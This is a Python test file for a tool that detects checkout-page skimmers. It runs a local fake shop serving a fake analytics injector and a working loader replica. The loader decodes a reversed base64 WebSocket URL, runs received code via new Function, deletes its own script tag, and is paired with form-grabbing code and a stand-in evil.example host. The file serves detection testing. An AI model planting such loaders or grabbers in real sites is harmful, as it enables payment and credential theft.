"""Tools 3 and 4 (``src/investigate``): the pure halves on fixtures, then a local store.

The store serves the field case's chain pointed at localhost: a checkout page (only with an item
in the cart; an empty cart is redirected to the cart page, whose served HTML prefetches /checkout/)
holding the fake Google Analytics injector, whose base64 argument is a loader on another site
(``localhost``) served no-store with wildcard CORS; the loader opens a WebSocket whose URL it holds
as base64 of the reversed string, sends {"method": "start", "host": ...}, receives {"code": ...}
and runs it with new Function, then removes its own script tag. Nothing reaches the real hosts.
"""
import asyncio
import json
import os
import threading

import pytest

from _support import requires_browser
from investigate_fixtures import LOADER_URL, b64, cart_html, checkout_html, fake_ga


# ---------- tool 3, pure: a served checkout page


def test_tool3_reports_line_column_and_decoded_url_of_the_one_line_snippet():
    from mandacaru.src.investigate.rendered import analyze_pages

    checkout = checkout_html()
    snippet_line = checkout.split("\n").index(fake_ga()) + 1
    result = analyze_pages({"cart": {"url": "https://shop.example/cart/", "html": cart_html()},
                            "checkout": {"url": "https://shop.example/checkout/", "html": checkout}},
                           "shop.example")
    assert len(result["findings"]) == 1
    finding = result["findings"][0]
    assert finding["location"]["url"] == "https://shop.example/checkout/"
    assert finding["location"]["line"] == snippet_line == 7
    assert finding["location"]["column"] == len("<script>") + 1
    assert finding["decoded_urls"] == [LOADER_URL]
    assert finding["checkout_only"] is True
    assert {"checkout_only", "analytics_vendor_arg_unused", "url_from_atob"} <= {h["id"] for h in finding["heuristics"]}
    assert finding["severity"] == "high"
    # jQuery, on both pages, is neither checkout-only nor flagged
    jquery = [s for s in result["scripts"]["checkout"] if s["kind"] == "external"][0]
    assert jquery["checkout_only"] is False and jquery["score"] == 0


def test_tool3_selective_serving_needs_two_variants_that_reached_the_checkout():
    from mandacaru.src.investigate.rendered import analyze_pages, selective_serving

    flagged = analyze_pages({"checkout": {"url": "u", "html": checkout_html()}}, "shop.example")
    clean = analyze_pages({"checkout": {"url": "u", "html": checkout_html(one_line_snippet="")}}, "shop.example")
    both = [{"variant": "desktop-chrome", "pages": {"checkout": {}}, "analysis": flagged},
            {"variant": "iphone-safari", "pages": {"checkout": {}}, "analysis": clean}]
    finding = selective_serving(both)
    assert finding["heuristics"][0]["id"] == "selective_serving" and "iphone-safari" in finding["heuristics"][0]["reason"]
    redirected = [both[0], {"variant": "clean-session", "redirected": True, "pages": {"checkout": {}}, "analysis": clean}]
    assert selective_serving(redirected) is None


# ---------- tool 4, pure: chains and frame links from hand-made CDP events


def _recorder_with_case():
    from mandacaru.src.investigate.dynamic import CdpRecorder
    from mandacaru.src.investigate.report import EvidenceStore

    rec = CdpRecorder(EvidenceStore(), "checkout")
    doc = "https://shop.example/checkout/"
    loader = "https://cdn.evil.example/jquery/data.js"
    rec._on_context({"context": {"id": 1, "auxData": {"isDefault": True}}})
    rec._on_request({"requestId": "D", "type": "Document", "request": {"url": doc, "method": "GET"},
                     "initiator": {"type": "other"}, "timestamp": 1.0})
    rec.set_body("D", checkout_html(one_line_snippet=fake_ga(loader)).encode())
    rec._on_load({"timestamp": 2.0})
    rec._on_request({"requestId": "S", "type": "Script", "request": {"url": loader, "method": "GET"}, "timestamp": 2.5,
                     "initiator": {"type": "script", "stack": {"callFrames": [
                         {"functionName": "", "url": doc, "lineNumber": 6, "columnNumber": 160, "scriptId": "9"}],
                         "parent": {"description": "load", "callFrames": []}}}})
    rec._on_response({"requestId": "S", "response": {"status": 200, "headers": {
        "Cache-Control": "no-store", "Access-Control-Allow-Origin": "*"}}})
    rec.set_body("S", "var ws = new WebSocket(atob('{}'));".format(b64("wss://live.example/ws"[::-1])).encode())
    rec._on_socket({"requestId": "W", "url": "wss://live.example/ws", "initiator": {"type": "script", "stack": {
        "callFrames": [{"functionName": "", "url": loader, "lineNumber": 0, "columnNumber": 9, "scriptId": "10"}]}}})
    code = "window.__x = function () { return document.forms; };\n" * 400
    rec._on_frame({"requestId": "W", "response": {"opcode": 1, "payloadData": json.dumps({"method": "start"})}}, "sent")
    rec._on_frame({"requestId": "W", "response": {"opcode": 1, "payloadData": json.dumps({"code": code})}}, "received")
    rec._on_script({"scriptId": "11", "url": "", "executionContextId": 1, "stackTrace": {"callFrames": [
        {"functionName": "onmessage", "url": loader, "lineNumber": 0, "columnNumber": 300, "scriptId": "10"}]}})
    rec.scripts["11"]["text"] = "(function anonymous(\n) {\n" + code + "\n})"
    rec.scripts["11"]["source"] = {"sha256": "x", "label": "runtime"}
    return rec, doc, loader


def test_tool4_chain_runs_document_line_to_executed_code():
    from mandacaru.src.investigate.dynamic import build_report

    rec, doc, loader = _recorder_with_case()
    findings = build_report({"checkout": {"recorder": rec, "url": doc}}, "shop.example")
    socket = next(f for f in findings if f["title"].startswith("WebSocket"))
    kinds = [(n["kind"], n.get("url"), n.get("line")) for n in socket["chain"]]
    assert kinds[:3] == [("document", doc, 7), ("script", loader, 1), ("websocket", "wss://live.example/ws", None)]
    assert kinds[3][0] == "executed_code" and socket["chain"][3]["called_from"] == loader
    ids = {h["id"] for h in socket["heuristics"]}
    assert {"ws_frame_javascript", "ws_message_executed", "offsite_websocket_on_checkout",
            "encoded_reversed_url_literal"} <= ids
    loader_finding = next(f for f in findings if f["location"]["url"] == loader)
    assert "no_store_wildcard_cors" in {h["id"] for h in loader_finding["heuristics"]}
    assert loader_finding["chain"][0]["kind"] == "document" and loader_finding["chain"][0]["line"] == 7
    # the document's own inline injector, as tool 3 reports it
    assert any(f["location"].get("line") == 7 and f["tool"] == "dynamic_capture" and f.get("decoded_urls") for f in findings)


# ---------- the local store, for the browser tests


SOCKET_CODE = ("window.__skimmed = (window.__skimmed || 0) + 1;\n"
               + "function grab(f) { var o = {}; for (var i = 0; i < f.elements.length; i++) { o[f.elements[i].name] = f.elements[i].value; } return o; }\n" * 120)


def _working_loader(ws_url):
    hidden = b64(ws_url[::-1])
    return ("(function(){var _0x5c2e=['" + hidden + "'];var u=atob(_0x5c2e[0]).split('').reverse().join('');"
            "var ws=new WebSocket(u);ws.onopen=function(){ws.send(JSON.stringify({method:'start',host:location.host}));};"
            "ws.onmessage=function(e){var d=JSON.parse(e.data);try{new Function(d.code)();}catch(x){"
            "var b=new Blob([d.code],{type:'text/javascript'});var s=document.createElement('script');"
            "s.src=URL.createObjectURL(b);document.head.appendChild(s);}};"
            "var me=document.currentScript;if(me){me.remove();}})();")


class Store:
    def __init__(self, port, ws_port):
        self.port = port
        self.ws_port = ws_port
        self.root = "http://127.0.0.1:{}/".format(port)
        self.loader = "http://localhost:{}/jquery/data.js".format(port)
        self.lock = threading.Lock()
        self.log = []
        self.ws_messages = []

    def hits(self, path):
        with self.lock:
            return [r for r in self.log if r["path"].startswith(path)]


@pytest.fixture(scope="module")
def store():
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
    from urllib.parse import parse_qs, urlsplit

    websockets = pytest.importorskip("websockets")
    from websockets.asyncio.server import serve

    class Server(ThreadingHTTPServer):
        daemon_threads = True

    product = {"id": 11, "name": "Mug", "type": "simple", "is_in_stock": True, "is_purchasable": True,
               "prices": {"price": "500"}}

    class Handler(BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.1"

        def log_message(self, *args):
            pass

        def _send(self, status, body=b"", ctype="text/html; charset=UTF-8", headers=()):
            self.send_response(status)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(body)))
            for name, value in headers:
                self.send_header(name, value)
            self.end_headers()
            if body and self.command != "HEAD":
                self.wfile.write(body)

        def _handle(self):
            st = self.server.store
            parts = urlsplit(self.path)
            query = parse_qs(parts.query)
            host = (self.headers.get("Host") or "").rsplit(":", 1)[0]
            with st.lock:
                st.log.append({"host": host, "method": self.command, "path": parts.path, "query": parts.query,
                               "ua": self.headers.get("User-Agent"), "dest": self.headers.get("Sec-Fetch-Dest")})
            in_cart = "cart=1" in (self.headers.get("Cookie") or "")
            if host == "localhost":
                if parts.path == "/jquery/data.js":
                    ws_url = "ws://localhost:{}/ws".format(st.ws_port)
                    return self._send(200, _working_loader(ws_url).encode(), "application/javascript",
                                      [("Cache-Control", "no-store"), ("Access-Control-Allow-Origin", "*")])
                return self._send(404)
            if parts.path == "/wp-json/wc/store/v1/products":
                return self._send(200, json.dumps([product]).encode(), "application/json")
            if parts.path == "/wp-json/wc/store/v1/cart":
                return self._send(200, json.dumps({"items_count": 1 if in_cart else 0}).encode(), "application/json")
            if self.command != "GET":
                return self._send(405)
            if "add-to-cart" in query:
                home = ('<html><body class="woocommerce-js"><script>var wc_add_to_cart_params = {"cart_url":'
                        '"http:\\/\\/127.0.0.1:%d\\/cart\\/"};</script></body></html>' % st.port)
                return self._send(200, home.encode(), headers=[("Set-Cookie", "cart=1; Path=/")])
            if parts.path == "/cart/":
                page = cart_html().replace("https://shop.example", st.root.rstrip("/"))
                page = page.replace("</head>", '<link rel="prefetch" href="/checkout/">\n</head>')
                return self._send(200, page.encode())
            if parts.path == "/checkout/":
                if not in_cart:
                    return self._send(302, headers=[("Location", st.root + "cart/")])
                page = checkout_html(one_line_snippet=fake_ga(st.loader)).replace("https://shop.example",
                                                                                   st.root.rstrip("/"))
                return self._send(200, page.encode())
            return self._send(404)

        do_GET = do_HEAD = do_POST = _handle

    loop = asyncio.new_event_loop()
    holder = {}

    async def on_socket(connection):
        async for message in connection:
            holder["store"].ws_messages.append(message)
            await connection.send(json.dumps({"code": SOCKET_CODE}))

    async def start():
        server = await serve(on_socket, "127.0.0.1", 0)
        return server

    ws_server = loop.run_until_complete(start())
    ws_port = ws_server.sockets[0].getsockname()[1]
    threading.Thread(target=loop.run_forever, daemon=True).start()
    srv = Server(("127.0.0.1", 0), Handler)
    srv.store = Store(srv.server_address[1], ws_port)
    holder["store"] = srv.store
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    yield srv.store
    srv.shutdown()
    loop.call_soon_threadsafe(ws_server.close)
    assert websockets  # imported to skip without the library


async def loopback(host):
    return host in ("127.0.0.1", "localhost")


@requires_browser
def test_tool3_fetches_cart_and_checkout_with_a_real_cart(store, tmp_path):
    from mandacaru.src.investigate.rendered import fetch_rendered
    from mandacaru.src.investigate.report import EvidenceStore

    before = len(store.hits("/"))
    result = asyncio.run(fetch_rendered(store.root, EvidenceStore(str(tmp_path)), host_allowed=loopback,
                                        variants=("desktop-chrome", "iphone-safari"), clean_session=True,
                                        rate_limit_s=0.05))
    desktop = result["variants"][0]
    assert desktop["cart_flow"]["ok"] and desktop["checkout_status"] == 200
    checkout_findings = [f for f in result["findings"] if f["location"].get("page") == "checkout"
                         and f["location"].get("variant") == "desktop-chrome"]
    assert len(checkout_findings) == 1
    finding = checkout_findings[0]
    assert finding["location"]["line"] == 7 and finding["location"]["column"] == len("<script>") + 1
    assert finding["decoded_urls"] == [store.loader]
    page = desktop["pages"]["checkout"]
    with open(page["path"], "rb") as handle:
        import hashlib
        assert hashlib.sha256(handle.read()).hexdigest() == page["sha256"] == page["body_sha256"]
    clean = result["variants"][-1]
    assert clean["variant"] == "clean-session" and clean["redirected"] is True
    assert not any(f["heuristics"][0]["id"] == "selective_serving" for f in result["findings"])
    hits = store.log[before:]
    adds = [h for h in hits if "add-to-cart" in h["query"]]
    assert len(adds) == 2  # once per variant, never again
    assert all(h["method"] == "GET" for h in hits)
    checkout_gets = [h for h in hits if h["path"] == "/checkout/"]
    assert all(h["dest"] == "document" for h in checkout_gets)
    assert not any(h["host"] == "localhost" for h in hits)  # tool 3 never fetches the loader


@requires_browser
def test_tool4_captures_the_socket_the_code_and_the_chain(store, tmp_path):
    from mandacaru.src.investigate.dynamic import capture
    from mandacaru.src.investigate.report import EvidenceStore

    before = len(store.hits("/"))
    result = asyncio.run(capture(store.root, EvidenceStore(str(tmp_path)), host_allowed_check=loopback,
                                 rate_limit_s=0.05, settle_s=3, dwell_s=3))
    assert result["cart_flow"]["ok"], result
    record = result["pages"]["checkout"]["record"]
    document = next(r for r in record["requests"] if r["type"] == "Document")
    assert document["body"] and document["body"]["sha256"]
    loader = next(r for r in record["requests"] if r["url"] == store.loader)
    assert loader["after_load"] is True
    assert loader["initiator"]["stack"]["frames"][0]["url"].endswith("/checkout/")

    socket = next(f for f in result["findings"] if f["title"] == "WebSocket from the checkout page")
    chain = socket["chain"]
    assert [n["kind"] for n in chain] == ["document", "script", "websocket", "executed_code"]
    assert chain[0]["line"] == 7 and chain[0]["sha256"] == document["body"]["sha256"]
    assert chain[1]["url"] == store.loader
    assert chain[2]["url"] == "ws://localhost:{}/ws".format(store.ws_port)
    assert chain[3]["runtime_kind"] == "eval_or_function" and chain[3]["called_from"] == store.loader
    ids = {h["id"] for h in socket["heuristics"]}
    assert {"ws_frame_javascript", "ws_message_executed", "offsite_websocket_on_checkout",
            "encoded_reversed_url_literal", "self_removal"} <= ids
    assert socket["severity"] == "high"
    sent = [f for f in socket["frames"] if f["direction"] == "sent"]
    assert sent and json.loads(store.ws_messages[-1]) == {"method": "start", "host": "127.0.0.1:{}".format(store.port)}
    loader_finding = next(f for f in result["findings"] if f["location"]["url"] == store.loader)
    assert "no_store_wildcard_cors" in {h["id"] for h in loader_finding["heuristics"]}
    hits = store.log[before:]
    assert len([h for h in hits if "add-to-cart" in h["query"]]) == 1
    assert not [h for h in hits if h["method"] == "POST"]  # nothing submitted


def _cli():
    import importlib.util

    path = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "tools", "investigate", "investigate.py")
    spec = importlib.util.spec_from_file_location("investigate_cli", path)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


@requires_browser
def test_cli_fetch_and_capture_write_reports(store, tmp_path):
    cli = _cli()
    out = tmp_path / "fetch"
    assert cli.main(["fetch", "--out", str(out), "--site", store.root, "--loopback-only", "--rate-limit", "0.05"]) == 1
    doc = json.load(open(out / "report.json"))
    assert doc["meta"]["command"] == "fetch"
    assert any(f["location"].get("page") == "checkout" and f["severity"] == "high" for f in doc["findings"])

    out = tmp_path / "capture"
    assert cli.main(["capture", "--out", str(out), "--site", store.root, "--loopback-only", "--rate-limit", "0.05"]) == 1
    doc = json.load(open(out / "report.json"))
    assert any(f.get("title") == "WebSocket from the checkout page" for f in doc["findings"])
    assert os.listdir(out / "evidence")
